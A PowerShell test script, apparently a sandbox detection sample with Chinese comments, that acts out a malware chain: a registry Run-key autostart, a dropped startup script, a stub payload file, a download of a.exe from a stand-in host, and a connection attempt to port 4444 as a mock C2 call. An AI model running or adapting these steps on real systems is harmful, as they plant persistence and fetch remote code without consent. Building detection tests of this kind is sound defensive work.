# 恶意行为样本（安全、不外传）：把典型的落地-持久化-外连链条演一遍。
# 用来验证真机沙箱能抓到行为链并判为恶意。
$ErrorActionPreference = 'SilentlyContinue'

# 1) 注册表自启动
New-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' `
  -Name 'C2H6OUpdater' -Value 'C:\Users\Public\upd.exe' -PropertyType String -Force | Out-Null

# 2) 往启动目录丢脚本
$startup = Join-Path $env:APPDATA 'Microsoft\Windows\Start Menu\Programs\Startup'
Set-Content -Path (Join-Path $startup 'svc.ps1') -Value 'Start-Process notepad.exe'

# 3) 释放一个批处理到临时目录
Set-Content -Path (Join-Path $env:TEMP 'payload.bat') -Value '@echo off' -Encoding ascii

# 4) 尝试解析并下载远程载荷（防火墙会挡住出站，但连接尝试会被记录）
try {
  Invoke-WebRequest -Uri 'http://update-check.top/a.exe' -OutFile (Join-Path $env:TEMP 'a.exe') -TimeoutSec 3
} catch { }

# 5) 尝试连一个常见的 C2 端口
try {
  $c = New-Object System.Net.Sockets.TcpClient
  $c.Connect('45.33.32.156', 4444)
  $c.Close()
} catch { }

Write-Output 'probe finished'
